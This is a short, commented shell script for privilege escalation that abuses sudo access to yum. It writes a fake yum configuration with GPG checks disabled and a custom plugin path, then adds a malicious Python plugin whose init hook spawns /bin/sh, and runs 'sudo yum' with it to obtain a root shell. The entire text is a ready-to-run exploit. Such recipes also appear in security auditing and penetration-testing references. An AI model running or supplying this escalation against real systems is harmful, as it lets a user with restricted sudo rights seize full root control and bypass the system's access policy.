# What it does: create a temporary directory with a fake yum config and malicious plugin.
# Why here: build the three files needed to inject a root shell into yum's plugin system.
TF=$(mktemp -d)

cat >$TF/x<<EOF
[main]
pluginpath=$TF
gpgcheck=0
EOF

cat >$TF/y.conf<<EOF
[main]
enabled=1
EOF

cat >$TF/y.py<<EOF
import os
import yum
from yum.plugins import PluginYumExit, TYPE_CORE, TYPE_INTERACTIVE
requires_api_version='2.1'
def init_hook(conduit):
  os.execl('/bin/sh','/bin/sh')
EOF

# What it does: execute yum with the custom config and malicious plugin.
# Why here: trigger the plugin injection to spawn a root shell.
sudo yum -c $TF/x --enableplugin=y
